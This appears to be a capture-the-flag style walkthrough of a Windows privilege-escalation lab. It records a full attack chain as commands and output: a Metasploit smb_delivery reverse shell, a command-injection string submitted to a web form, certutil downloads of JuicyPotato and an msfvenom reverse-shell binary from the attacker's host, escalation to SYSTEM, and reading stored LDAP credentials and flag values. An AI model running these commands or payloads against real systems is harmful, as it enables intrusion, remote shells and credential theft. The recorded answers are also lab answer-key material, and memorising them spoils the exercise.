ip address is  http://10.129.142.87/

```bash
sudo msfconsole 
msf6 > search smb_delivery

Matching Modules
================

   #  Name                              Disclosure Date  Rank       Check  Description
   -  ----                              ---------------  ----       -----  -----------
   0  exploit/windows/smb/smb_delivery  2016-07-26       excellent  No     SMB Delivery
   1    \_ target: DLL                  .                .          .      .
   2    \_ target: PSH                  .                .          .      .


Interact with a module by name or index. For example info 2, use 2 or use exploit/windows/smb/smb_delivery
After interacting with a module you can manually set a TARGET with set TARGET 'PSH'

msf6 > use 0
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf6 exploit(windows/smb/smb_delivery) > set srvhost tun0
srvhost => 10.10.14.162
msf6 exploit(windows/smb/smb_delivery) > set lhost tun0
lhost => tun0
msf6 exploit(windows/smb/smb_delivery) > exploit
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.

[*] Started reverse TCP handler on 10.10.14.162:4444 
[*] Server is running. Listening on 10.10.14.162:445
msf6 exploit(windows/smb/smb_delivery) > [*] Server started.
[*] Run the following command on the target machine:
rundll32.exe \\10.10.14.162\qWpH\test.dll,0
[*] Sending stage (177734 bytes) to 10.129.142.87
[*] Meterpreter session 1 opened (10.10.14.162:4444 -> 10.129.142.87:49671) at 2025-06-25 21:42:42 -0400
sessions

Active sessions
===============

  Id  Name  Type                     Information                                   Connection
  --  ----  ----                     -----------                                   ----------
  1         meterpreter x86/windows  IIS APPPOOL\DefaultAppPool @ WINLPE-SKILLS1-  10.10.14.162:4444 -> 10.129.142.87:49671 (10.129.142.87)

msf6 exploit(windows/smb/smb_delivery) > sessions -i 1
[*] Starting interaction with 1...


```

we have to write on website
```bash
127.0.0.1 &&rundll32.exe \\10.10.14.162\qWpH\test.dll,0

```

```bash
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled



```

```bash
c:\windows\system32\inetsrv>wmic qfe list brief /format:table
```

```output
wmic qfe list brief /format:table
Description      FixComments  HotFixID   InstallDate  InstalledBy          InstalledOn  Name  ServicePackInEffect  Status  
Update                        KB3199986               NT AUTHORITY\SYSTEM  11/21/2016                                      
Security Update               KB3200970               NT AUTHORITY\SYSTEM  11/21/2016  
```

so the answer of a question is

```bash
3199986&3200970
```

we check whether it is vulnerable to godpatatoexe
```bash
PS C:\> Get-Service | Where-Object { $_.Status -eq 'Running' -and $_.Name -match 'rpc' }
Get-Service | Where-Object { $_.Status -eq 'Running' -and $_.Name -match 'rpc' }

Status   Name               DisplayName                           
------   ----               -----------                           
Running  RpcEptMapper       RPC Endpoint Mapper                   
Running  RpcSs              Remote Procedure Call (RPC)           
```

we download juicypatato .exe

```bash
PS C:\users\public> certutil -urlcache -split -f http://10.10.14.162:8080/JuicyPotato.exe C:\Users\Public\JuicyPotato.exe
```

we also create rev1 shell
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.x.x LPORT=4444 -f exe > rev1.exe

```

also download this
```bash
c:\Users\Public>certutil -urlcache -split -f http://10.10.14.162:8080/rev1.exe C:\Users\Public\rev1.exe
```

now lets run juicy patato
```bash
c:\Users\Public>JuicyPotato.exe -l 1337 -p C:\Users\Public\rev1.exe -t * -c {e60687f7-01a1-40aa-86ac-db1cbf673334} 

```

we get reverse shell
```bash
nc -lvnp 80  
listening on [any] 80 ...
connect to [10.10.14.162] from (UNKNOWN) [10.129.142.87] 49694
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system


```

so we find  2nd answer 

```bash
C:\Users\Administrator\.ApacheDirectoryStudio\.metadata\.plugins\org.apache.directory.studio.connection.core>type connections.xml
```

```output
<connections>
  <connection id="21f81b55-9e67-4f2a-b9e7-1939d662f017" name="LDAP.inlanefreight.local" host="dc01.inlanefreight.local" port="389" encryptionMethod="NONE" authMethod="SIMPLE" bindPrincipal="ldapadmin" bindPassword="car3ful_st0rinG_cr3d$" saslRealm="" saslQop="AUTH" saslSecStrenght="HIGH" saslMutualAuth="false" krb5CredentialsConf="USE_NATIVE" krb5Config="DEFAULT" krb5ConfigFile="" krb5Realm="" krb5KdcHost="" krb5KdcPort="88" readOnly="false" timeout="30000">
    <extendedProperties>
      <extendedProperty key="ldapbrowser.baseDn"/>
      <extendedProperty key="ldapbrowser.pagedSearch" value="false"/>
      <extendedProperty key="ldapbrowser.modifyModeNoEMR" value="0"/>
      <extendedProperty key="ldapbrowser.fetchSubentries" value="false"/>
      <extendedProperty key="ldapbrowser.aliasesDereferencingMethod" value="1"/>
      <extendedProperty key="ldapbrowser.manageDsaIT" value="false"/>
      <extendedProperty key="ldapbrowser.pagedSearchScrollMode" value="true"/>
      <extendedProperty key="ldapbrowser.pagedSearchSize" value="100"/>
      <extendedProperty key="ldapbrowser.fetchOperationalAttributes" value="false"/>
      <extendedProperty key="ldapbrowser.modifyMode" value="0"/>
      <extendedProperty key="ldapbrowser.timeLimit" value="0"/>
      <extendedProperty key="ldapbrowser.fetchBaseDns" value="true"/>
      <extendedProperty key="ldapbrowser.countLimit" value="1000"/>
      <extendedProperty key="ldapbrowser.referralsHandlingMethod" value="3"/>
      <extendedProperty key="ldapbrowser.modifyOrder" value="0"/>
    </extendedProperties>
  </connection>
</connections>


```

so the answer of 2nd question

```bash
car3ful_st0rinG_cr3d$
```


so the answer of 3rd question

```bash
C:\Users\Administrator\Desktop>type flag.txt
type flag.txt
Ev3ry_sysadm1ns_n1ghtMare!
```


```bash
C:\Users\Administrator\Music>type  confidential.txt
type  confidential.txt
5e5a7dafa79d923de3340e146318c31a
```

